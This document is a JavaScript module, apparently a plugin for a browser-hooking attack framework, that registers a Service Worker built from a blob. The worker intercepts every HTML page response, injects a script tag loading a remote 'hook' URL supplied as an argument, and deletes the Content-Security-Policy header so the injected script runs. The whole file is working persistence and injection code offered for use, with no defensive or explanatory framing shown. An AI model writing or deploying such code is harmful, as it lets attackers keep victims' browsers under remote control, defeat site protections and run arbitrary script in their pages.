// Install Service Worker that injects hook into all HTML responses
(async function(args, report) {
  var hookUrl = (args && args.hook_url) || '';
  var scope = (args && args.scope) || '/';

  if (!('serviceWorker' in navigator)) {
    return { success: false, error: 'ServiceWorker not supported' };
  }

  var swCode = [
    'var HOOK_URL = ' + JSON.stringify(hookUrl) + ';',
    '',
    'self.addEventListener("install", function(e) {',
    '  self.skipWaiting();',
    '});',
    '',
    'self.addEventListener("activate", function(e) {',
    '  e.waitUntil(clients.claim());',
    '});',
    '',
    'self.addEventListener("fetch", function(e) {',
    '  var req = e.request;',
    '  var accept = req.headers.get("Accept") || "";',
    '  if (req.method !== "GET" || accept.indexOf("text/html") === -1) return;',
    '',
    '  e.respondWith(',
    '    fetch(req).then(function(response) {',
    '      if (!response || response.status !== 200 || response.type === "opaque") {',
    '        return response;',
    '      }',
    '      var ct = response.headers.get("Content-Type") || "";',
    '      if (ct.indexOf("text/html") === -1) return response;',
    '',
    '      return response.text().then(function(body) {',
    '        var tag = \'<script src="\' + HOOK_URL + \'"><\\/script>\';',
    '        var injected;',
    '        var lower = body.toLowerCase();',
    '        var headIdx = lower.indexOf("<head>");',
    '        if (headIdx !== -1) {',
    '          var insertAt = headIdx + 6;',
    '          injected = body.substring(0, insertAt) + tag + body.substring(insertAt);',
    '        } else {',
    '          var htmlIdx = lower.indexOf("<html");',
    '          if (htmlIdx !== -1) {',
    '            var closeTag = body.indexOf(">", htmlIdx);',
    '            if (closeTag !== -1) {',
    '              var insertAt2 = closeTag + 1;',
    '              injected = body.substring(0, insertAt2) + tag + body.substring(insertAt2);',
    '            } else {',
    '              injected = tag + body;',
    '            }',
    '          } else {',
    '            injected = tag + body;',
    '          }',
    '        }',
    '',
    '        var headers = new Headers(response.headers);',
    '        headers.delete("Content-Security-Policy");',
    '        headers.delete("Content-Length");',
    '',
    '        return new Response(injected, {',
    '          status: response.status,',
    '          statusText: response.statusText,',
    '          headers: headers',
    '        });',
    '      });',
    '    }).catch(function(err) {',
    '      return fetch(req);',
    '    })',
    '  );',
    '});'
  ].join('\n');

  var blob = new Blob([swCode], { type: 'application/javascript' });
  var swUrl = URL.createObjectURL(blob);

  try {
    var reg = await navigator.serviceWorker.register(swUrl, { scope: scope });

    var sw = reg.installing || reg.waiting || reg.active;
    var state = sw ? sw.state : 'unknown';

    await new Promise(function(resolve) {
      if (reg.active) { resolve(); return; }
      var target = reg.installing || reg.waiting;
      if (!target) { resolve(); return; }
      target.addEventListener('statechange', function() {
        if (target.state === 'activated' || target.state === 'redundant') {
          resolve();
        }
      });
      setTimeout(resolve, 5000);
    });

    var finalReg = await navigator.serviceWorker.getRegistration(scope);
    var finalState = 'unknown';
    if (finalReg) {
      var activeSw = finalReg.active || finalReg.waiting || finalReg.installing;
      finalState = activeSw ? activeSw.state : 'registered';
    }

    return {
      success: true,
      state: finalState,
      scope: finalReg ? finalReg.scope : scope,
      scriptURL: swUrl,
      hookUrl: hookUrl,
      timestamp: Date.now()
    };
  } catch(e) {
    return {
      success: false,
      error: e.message,
      note: 'SW registration requires HTTPS or localhost',
      timestamp: Date.now()
    };
  }
})
